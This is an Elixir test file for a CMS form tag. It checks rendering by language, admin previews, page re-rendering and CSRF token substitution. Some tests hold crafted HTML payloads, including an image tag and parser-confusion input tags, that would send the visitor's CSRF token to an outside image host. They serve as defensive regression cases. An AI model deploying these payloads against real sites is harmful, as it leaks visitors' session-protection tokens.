defmodule Brando.Forms.FormTagTest do
  use Brando.ConnCase, async: true

  alias Brando.Factory
  alias Brando.Forms
  alias Brando.Forms.Delivery
  alias Brando.Forms.Form
  alias Brando.Translations

  setup do
    user = Factory.insert(:random_user)

    {:ok, english} =
      Forms.create_form(
        %{
          "title" => "Contact",
          "key" => "contact",
          "language" => "en",
          "status" => "published",
          "fields" => [%{"key" => "email", "type" => "email", "label" => "Email"}]
        },
        user
      )

    {:ok, norwegian} = Translations.create_target(Form, english.id, :no, user)
    [field] = Forms.list_forms_by_key("contact") |> Enum.find(&(&1.id == norwegian.id)) |> Map.fetch!(:fields)

    {:ok, _} =
      Forms.update_form(
        norwegian.id,
        %{"status" => "published", "fields" => [%{"id" => field.id, "label" => "E-post"}]},
        user
      )

    %{user: user, english: english, norwegian: norwegian}
  end

  defp render(template, assigns) do
    Brando.Villain.parse_and_render(template, Liquex.Context.new(assigns))
  end

  test "a form key renders the published form in the entry's language" do
    html = render("{% form 'contact' %}", %{"language" => "no"})

    assert html =~ ~s(<form id="form-contact")
    assert html =~ ~s(action="/__brando/forms/contact")
    assert html =~ "E-post"
    assert html =~ ~s(name="_language" value="no")
    # Stored with the block, so the token is filled in per request
    assert html =~ ~s(<input type="hidden" name="_csrf_token" value="$csrftoken">)
    # A cache in front of the site keeps the token; the script asks for a fresh one
    assert html =~ ~s(data-site-form-token="/__brando/forms/csrf-token")

    assert render("{% form 'contact' %}", %{"language" => "en"}) =~ ">\n  Email"
  end

  test "args set the class and id" do
    html = render("{% form 'contact' { class: 'wide', id: 'contact-us' } %}", %{"language" => "en"})
    assert html =~ ~s(<form id="contact-us")
    assert html =~ ~s(class="site-form wide")
  end

  test "the configured component renders the form" do
    put_test_env(Brando.Forms, component: {__MODULE__, :custom_form})

    assert render("{% form 'contact' %}", %{"language" => "en"}) =~ ~s(<div class="custom-form">contact</div>)
  end

  def custom_form(assigns), do: {:safe, ~s(<div class="custom-form">#{assigns.form.key}</div>)}

  test "the admin renders a preview that cannot be submitted" do
    html = render("{% form 'contact' %}", %{"language" => "en", "brando_render_for_admin" => true})

    assert html =~ ~s(<div id="form-contact")
    refute html =~ "<form"
    refute html =~ "_csrf_token"
    refute html =~ "data-site-form-token"
  end

  test "a form that is not published in the language renders a comment", %{user: user, norwegian: norwegian} do
    {:ok, _} = Forms.update_form(norwegian.id, %{"status" => "draft"}, user)

    assert render("{% form 'contact' %}", %{"language" => "no"}) =~ "<!-- form \"contact\" is not published in no -->"
  end

  test "a form var shows the form in the page's language", %{user: user, english: english} do
    {:ok, module} =
      Brando.Content.create_module(
        Factory.params_for(:module, %{
          code: "{% form contact %}",
          name: "Form",
          namespace: "all",
          help_text: "Help",
          vars: [%{key: "contact", label: "Contact", type: "form"}]
        }),
        user
      )

    block = %{
      block: %{
        type: :module,
        source: "Elixir.Brando.Pages.Page.Blocks",
        module_id: module.id,
        uid: Brando.Utils.generate_uid(),
        refs: [],
        vars: [%{key: "contact", label: "Contact", type: :form, form_id: english.id}]
      }
    }

    html = Brando.Villain.parse([block], %Brando.Pages.Page{language: :no})
    assert html =~ "E-post"
  end

  test "finalize fills in the visitor's token on a dynamic site" do
    html = render("{% form 'contact' %}", %{"language" => "en"})
    finalized = Delivery.finalize(html)

    refute finalized =~ "$csrftoken"
    assert finalized =~ ~s(name="_csrf_token" value="#{Plug.CSRFProtection.get_csrf_token()}")
    assert Delivery.finalize("<p>No form</p>") == "<p>No form</p>"
  end

  # Content can carry the placeholder too: synced Markdown, an editor's text or an
  # AI proposal. Outside the form's own token input it must stay as it is, or
  # every visitor's browser would send their token to the image's host.
  @exfiltrating_image ~s(<p><img src="https://images.example.net/pixel.gif?t=$csrftoken" alt="$csrftoken"></p>)

  test "finalize fills in only the form's token input" do
    form = render("{% form 'contact' %}", %{"language" => "en"})
    html = @exfiltrating_image <> "<p>Write $csrftoken here</p>" <> form
    finalized = Delivery.finalize(html)

    assert finalized =~ @exfiltrating_image
    assert finalized =~ "<p>Write $csrftoken here</p>"

    assert [_, token] = Regex.run(~r/name="_csrf_token" value="([^"]+)"/, finalized)
    refute token == "$csrftoken"
    assert Plug.CSRFProtection.valid_state_and_csrf_token?(Plug.CSRFProtection.dump_state(), token)
  end

  test "finalize leaves inputs that are not the form's token input" do
    cases = [
      ~s(<input type="hidden" name="_csrf_token" value="$csrftoken-x">),
      ~s(<input type="hidden" name="q" value="$csrftoken">),
      ~s(<input type="text" name="_csrf_token" value="$csrftoken">),
      # An image input loads its src; the attributes are only text inside it
      ~s(<input type="image" src='https://images.example.net/?a name="_csrf_token" value="$csrftoken"'>),
      ~s(<input type="hidden" alt='x name="_csrf_token" value="$csrftoken"'>),
      # A browser starts the next attribute right after a quote or a slash
      ~s(<input x=""type="image"src='https://images.example.net/?a type="hidden" name="_csrf_token" value="$csrftoken"'>),
      ~s(<input/type="image"/src='https://images.example.net/?a type="hidden" name="_csrf_token" value="$csrftoken"'>),
      # A vertical tab is not whitespace in HTML
      "<input x=y\vtype=hidden type=image name=_csrf_token src=https://images.example.net/?\vvalue=$csrftoken>",
      # An input inside another tag's attribute, a comment or a script is not a tag
      ~s(<img src='https://images.example.net/?<input type="hidden" name="_csrf_token" value="$csrftoken">'>),
      ~s(<!-- <input type="hidden" name="_csrf_token" value="$csrftoken"> -->),
      ~s(<script>let s = '<input type="hidden" name="_csrf_token" value="$csrftoken">'</script>),
      # A quote in an attribute name starts no value
      ~s(<img x"=1 src='https://images.example.net/?"><input type="hidden" name="_csrf_token" value="$csrftoken">'>),
      # A custom element named like a raw-text one is not raw text
      ~s(<title-card><img src='https://images.example.net/?</title><input type="hidden" name="_csrf_token" value="$csrftoken">'></title-card>)
    ]

    for html <- cases, do: assert(Delivery.finalize(html) == html)
  end

  test "finalize fills in a site component's token input whatever its attribute order" do
    html = ~s(<form><input value="$csrftoken" name="_csrf_token" type="hidden" /></form>)
    finalized = Delivery.finalize(html)

    refute finalized =~ "$csrftoken"
    assert finalized =~ ~r{<input value="[^"$]+" name="_csrf_token" type="hidden" />}

    single_quoted = Delivery.finalize(~s(<input type='hidden' name = '_csrf_token' value = '$csrftoken'>))
    refute single_quoted =~ "$csrftoken"
    assert single_quoted =~ ~r{<input type='hidden' name = '_csrf_token' value="[^"$]+">}

    phoenix = Delivery.finalize(~s(<form><INPUT name="_csrf_token" type="hidden" hidden value="$csrftoken"/></form>))
    assert phoenix =~ ~r{<INPUT name="_csrf_token" type="hidden" hidden value="[^"$]+"/></form>}
  end

  test "a HEEx module renders the form with its slots", %{user: user} do
    {:ok, module} =
      Brando.Content.create_module(
        Factory.params_for(:module, %{
          type: :heex,
          code: ~s(<.site_form form="contact"><:submit>Go</:submit></.site_form>),
          name: "Form",
          namespace: "all",
          help_text: "Help"
        }),
        user
      )

    block = %{
      block: %{
        type: :module,
        source: "Elixir.Brando.Pages.Page.Blocks",
        module_id: module.id,
        uid: Brando.Utils.generate_uid(),
        refs: [],
        vars: []
      }
    }

    html = Brando.Villain.parse([block], %Brando.Pages.Page{language: :no})
    assert html =~ "E-post"
    assert html =~ ~r/<button[^>]*>\s*Go\s*<\/button>/
    assert html =~ "$csrftoken"
  end

  test "a form lists the pages holding it in any language, and its delete dialog names them", %{
    user: user,
    english: english,
    norwegian: norwegian
  } do
    {:ok, module} =
      Brando.Content.create_module(
        Factory.params_for(:module, %{
          code: "{% form contact %}",
          name: "Form",
          namespace: "all",
          help_text: "Help",
          vars: [%{key: "contact", label: "Contact", type: "form"}]
        }),
        user
      )

    page =
      Brando.Repo.insert!(%Brando.Pages.Page{
        title: "Get in touch",
        uri: "contact",
        language: :en,
        status: :published,
        template: "default.html",
        creator_id: user.id
      })

    params = %{
      "uid" => Brando.Utils.generate_uid(),
      "type" => "module",
      "module_id" => module.id,
      "creator_id" => user.id,
      "source" => to_string(Brando.Pages.Page.Blocks),
      "vars" => [%{"key" => "contact", "label" => %{"en" => "Contact"}, "type" => "form", "form_id" => english.id}]
    }

    block =
      %Brando.Content.Block{} |> Brando.Content.Block.recursive_block_changeset(params, user) |> Brando.Repo.insert!()

    Brando.Repo.insert!(struct(Brando.Pages.Page.Blocks, %{entry_id: page.id, block_id: block.id, sequence: 0}))

    assert [%{label: "Get in touch", url: url}] = Forms.list_usage("contact")
    assert url =~ "/admin/pages/update/#{page.id}"
    assert Forms.list_usage("newsletter") == []

    # Deleting the Norwegian form takes it from Norwegian pages holding the form
    description = BrandoAdmin.LiveView.Listing.DeleteDescription.describe(Form, Brando.Repo.get!(Form, norwegian.id))
    assert description.html =~ "Get in touch"
  end

  test "saving a form re-renders the pages that hold it", %{user: user, english: english} do
    {:ok, module} =
      Brando.Content.create_module(
        Factory.params_for(:module, %{
          code: "{% form contact %}",
          name: "Form",
          namespace: "all",
          help_text: "Help",
          vars: [%{key: "contact", label: "Contact", type: "form"}]
        }),
        user
      )

    page =
      Brando.Repo.insert!(%Brando.Pages.Page{
        title: "Contact",
        uri: "contact",
        language: :en,
        status: :published,
        template: "default.html",
        creator_id: user.id
      })

    params = %{
      "uid" => Brando.Utils.generate_uid(),
      "type" => "module",
      "module_id" => module.id,
      "creator_id" => user.id,
      "source" => to_string(Brando.Pages.Page.Blocks),
      "vars" => [%{"key" => "contact", "label" => %{"en" => "Contact"}, "type" => "form", "form_id" => english.id}]
    }

    block =
      %Brando.Content.Block{} |> Brando.Content.Block.recursive_block_changeset(params, user) |> Brando.Repo.insert!()

    Brando.Repo.insert!(struct(Brando.Pages.Page.Blocks, %{entry_id: page.id, block_id: block.id, sequence: 0}))
    Brando.Content.Blocks.render_entry(Brando.Pages.Page, page.id)
    assert Brando.Repo.get!(Brando.Pages.Page, page.id).rendered_blocks =~ "Email"

    [field] = Forms.get_published_form("contact", "en").fields
    {:ok, _} = Forms.update_form(english.id, %{"fields" => [%{"id" => field.id, "label" => "Your email"}]}, user)

    assert Brando.Repo.get!(Brando.Pages.Page, page.id).rendered_blocks =~ "Your email"
  end
end
